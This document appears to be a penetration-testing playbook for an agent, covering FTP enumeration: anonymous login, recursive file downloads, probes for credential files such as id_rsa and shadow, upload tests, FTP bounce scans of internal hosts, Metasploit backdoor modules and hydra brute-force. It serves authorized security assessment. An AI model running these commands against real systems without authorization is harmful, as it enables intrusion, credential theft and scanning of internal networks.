---
name: ftp-anonymous-enumeration
description: >
  FTP anonymous login testing, directory listing and file access, FTP bounce
  scanning, identifying writable directories, ProFTPd/vsFTPd exploitation,
  passive vs active mode testing. Use when testing FTP anonymous access or
  enumerating FTP server contents.
---

# FTP Anonymous Enumeration

## Purpose

Enumerate FTP services to test anonymous login access, discover accessible
files and directories, identify writable directories for file upload,
test FTP bounce scanning capabilities, and fingerprint FTP server software
for known vulnerabilities. FTP services remain common in enterprise
environments and frequently expose sensitive files through anonymous access,
misconfigured permissions, and unpatched server software.

## Prerequisites

- Network access to target FTP ports (TCP 20/21, or custom ports)
- Tools installed: ftp client, lftp, nmap, wget, curl, hydra, medusa,
  metasploit framework, netcat
- Understanding of FTP active vs passive mode and their firewall implications
- Knowledge of common FTP server software (vsFTPd, ProFTPd, Pure-FTPd,
  FileZilla Server, IIS FTP)
- Target IP addresses or ranges

## Core Workflow

### Phase 1: FTP Service Discovery and Fingerprinting

Identify FTP services and determine server software versions.

1. Scan for FTP services:
   ```
   nmap -p 21,990 --open -sV -oA ftp-discovery <target-range>
   ```

2. Scan for FTP on non-standard ports:
   ```
   nmap -p 21,2121,8021,990 --open -sV <target-range>
   ```

3. FTP banner grab:
   ```
   nc -nv <target> 21
   ```

4. Nmap FTP service enumeration:
   ```
   nmap -p 21 -sV --script ftp-syst -oN ftp-syst.txt <target>
   ```

5. Nmap comprehensive FTP scripts:
   ```
   nmap -p 21 --script "ftp-*" -oN ftp-all-scripts.txt <target>
   ```

6. Banner analysis for version identification:
   ```
   nmap -p 21 -sV --version-intensity 5 -oN ftp-version.txt <target>
   ```

7. FTPS (FTP over SSL/TLS) detection:
   ```
   nmap -p 990 --open -sV <target>
   nmap -p 21 --script ssl-enum-ciphers <target>
   ```

### Phase 2: Anonymous Login Testing

Test for anonymous FTP access.

1. Test anonymous login with ftp client:
   ```
   ftp <target>
   # Username: anonymous
   # Password: anonymous@test.com
   ```

2. Nmap anonymous login check:
   ```
   nmap -p 21 --script ftp-anon -oN ftp-anon.txt <target>
   ```

3. Automated anonymous login test:
   ```
   echo -e "USER anonymous\r\nPASS anonymous@test.com\r\nQUIT" | nc -nv <target> 21
   ```

4. Test with empty password:
   ```
   echo -e "USER anonymous\r\nPASS \r\nQUIT" | nc -nv <target> 21
   ```

5. Test common anonymous credentials:
   ```
   # anonymous : anonymous
   # anonymous : anonymous@domain.com
   # anonymous : (empty)
   # ftp : ftp
   # guest : guest
   ```

6. Curl anonymous FTP test:
   ```
   curl -v ftp://anonymous:anonymous@<target>/
   ```

7. Batch anonymous testing across targets:
   ```
   nmap -p 21 --script ftp-anon -oA ftp-anon-batch <target-range>
   ```

8. Metasploit anonymous FTP scanner:
   ```
   msfconsole -q -x "use auxiliary/scanner/ftp/anonymous; \
     set RHOSTS <target-range>; run; exit"
   ```

### Phase 3: Directory and File Enumeration

List all accessible directories and files on the FTP server.

1. Recursive directory listing with lftp:
   ```
   lftp -u anonymous,anonymous@test.com <target> -e "find; quit"
   ```

2. Directory listing with ftp client:
   ```
   ftp <target>
   # After anonymous login:
   ls -la
   cd <directory>
   ls -la
   ```

3. Recursive directory listing with curl:
   ```
   curl -s ftp://anonymous:anonymous@<target>/ --list-only
   ```

4. Recursive download with wget:
   ```
   wget -r -np --ftp-user=anonymous --ftp-password=anonymous@test.com \
     ftp://<target>/ -P /tmp/ftp-loot/
   ```

5. Download specific file:
   ```
   curl -o /tmp/loot/filename ftp://anonymous:anonymous@<target>/path/to/filename
   ```

6. Nmap FTP directory listing:
   ```
   nmap -p 21 --script ftp-anon -oN ftp-listing.txt <target>
   ```

7. Search for sensitive files:
   ```
   lftp -u anonymous,anonymous@test.com <target> -e \
     "find | grep -iE '\.(conf|cfg|ini|bak|sql|key|pem|pfx|kdbx|txt|xml|csv|xlsx|docx|pdf)$'; quit"
   ```

8. Check for common sensitive files:
   ```
   for file in .htaccess .htpasswd web.config wp-config.php config.php \
     database.yml .env id_rsa authorized_keys shadow passwd; do
     curl -s -o /dev/null -w "%{http_code} ${file}\n" \
       ftp://anonymous:anonymous@<target>/${file}
   done
   ```

9. Check hidden files (dot files):
   ```
   curl -s ftp://anonymous:anonymous@<target>/ -Q "-LIST -a"
   ```

### Phase 4: Write Access Testing

Identify directories with write permissions for file upload.

1. Test write access by uploading a file:
   ```
   echo "pentest-write-test" > /tmp/ftp-test.txt
   curl -T /tmp/ftp-test.txt ftp://anonymous:anonymous@<target>/ftp-test.txt
   ```

2. Test write access with ftp client:
   ```
   ftp <target>
   # After anonymous login:
   put /tmp/ftp-test.txt ftp-test.txt
   ```

3. Test directory creation:
   ```
   curl ftp://anonymous:anonymous@<target>/ -Q "MKD pentest-dir"
   ```

4. Test directory permissions across all accessible directories:
   ```
   lftp -u anonymous,anonymous@test.com <target> -e \
     "find -d | while read dir; do
       echo \"Testing: \$dir\"
       put /tmp/ftp-test.txt -o \${dir}/ftp-test.txt 2>&1
     done; quit"
   ```

5. Nmap writable FTP check:
   ```
   nmap -p 21 --script ftp-anon --script-args ftp-anon.maxlist=10 <target>
   ```

6. Clean up test files:
   ```
   curl ftp://anonymous:anonymous@<target>/ -Q "DELE ftp-test.txt"
   curl ftp://anonymous:anonymous@<target>/ -Q "RMD pentest-dir"
   ```

7. Check CHMOD/SITE permissions:
   ```
   ftp <target>
   # After login:
   site chmod 777 /tmp
   site help
   ```

### Phase 5: FTP Bounce Scanning

Use FTP PORT command to scan internal networks through the FTP server.

1. Test for FTP bounce capability:
   ```
   nmap -p 21 --script ftp-bounce -oN ftp-bounce.txt <target>
   ```

2. Nmap FTP bounce port scan:
   ```
   nmap -Pn -b anonymous:anonymous@<ftp-target> <internal-target>
   ```

3. Manual FTP bounce test:
   ```
   ftp <target>
   # After login:
   # PORT command to redirect data channel to internal host
   PORT <internal-ip-commas>,<port-hi>,<port-lo>
   LIST
   ```

4. Metasploit FTP bounce scanner:
   ```
   msfconsole -q -x "use auxiliary/scanner/portscan/ftpbounce; \
     set RHOSTS <internal-target>; set FTPHOST <ftp-server>; \
     set FTPUSER anonymous; set FTPPASS anonymous@test.com; run; exit"
   ```

5. Test PASV response for internal IP disclosure:
   ```
   echo -e "USER anonymous\r\nPASS anonymous@test.com\r\nPASV\r\nQUIT" | \
     nc -nv <target> 21
   ```

### Phase 6: FTP Server Vulnerability Assessment

Check for known vulnerabilities in FTP server software.

1. Check for vsFTPd 2.3.4 backdoor:
   ```
   nmap -p 21 --script ftp-vsftpd-backdoor -oN vsftpd-backdoor.txt <target>
   ```

2. Metasploit vsFTPd backdoor exploit:
   ```
   msfconsole -q -x "use exploit/unix/ftp/vsftpd_234_backdoor; \
     set RHOSTS <target>; check; exit"
   ```

3. Check for ProFTPd mod_copy vulnerability:
   ```
   # Test SITE CPFR/SITE CPTO commands
   nc -nv <target> 21
   SITE CPFR /etc/passwd
   SITE CPTO /tmp/passwd.bak
   ```

4. Nmap ProFTPd mod_copy check:
   ```
   nmap -p 21 --script ftp-proftpd-backdoor -oN proftpd-backdoor.txt <target>
   ```

5. Test for STARTTLS and brute-force common credentials:
   ```
   echo -e "AUTH TLS\r\n" | nc -nv <target> 21
   hydra -l admin -P /usr/share/seclists/Passwords/Common-Credentials/top-passwords-shortlist.txt \
     ftp://<target> -t 4 -W 3
   ```

## Quick Reference

| Task                          | Command                                              |
|-------------------------------|------------------------------------------------------|
| Discover FTP services         | `nmap -p 21,990 --open -sV <range>`                 |
| Test anonymous login          | `nmap -p21 --script ftp-anon <target>`               |
| Recursive file listing        | `lftp -u anonymous,a@a <target> -e "find; quit"`    |
| Recursive download            | `wget -r ftp://anonymous:a@<target>/`                |
| Test write access             | `curl -T test.txt ftp://anonymous:a@<target>/`       |
| FTP bounce scan               | `nmap -Pn -b anonymous:a@<target> <internal>`        |
| vsFTPd backdoor check         | `nmap -p21 --script ftp-vsftpd-backdoor <target>`   |
| ProFTPd backdoor check        | `nmap -p21 --script ftp-proftpd-backdoor <target>`  |
| PASV IP disclosure            | `echo "PASV" after anonymous login`                  |
| FTP brute-force               | `hydra -l admin -P pass.txt ftp://<target>`          |

## Constraints

- Always operate within the authorized scope of engagement.
- Anonymous FTP access may be intentional (public file servers); verify with
  client whether anonymous access is expected.
- Recursive downloads from large FTP servers can consume significant disk
  space and bandwidth; apply size limits.
- File uploads to writable directories must be cleaned up after testing.
- FTP bounce scanning targets internal hosts that may be out of scope;
  confirm scope before bounce scanning.
- FTP credentials are transmitted in cleartext; be aware of network monitoring.
- vsFTPd backdoor exploit provides shell access; only test with authorization.
- ProFTPd mod_copy can read/write arbitrary files; use responsibly.
- Rate-limit brute-force attempts to avoid account lockout or service disruption.
- PASV mode IP disclosure reveals internal addressing; include in findings.
- Document all accessible files, writable directories, and vulnerabilities
  for the engagement report.
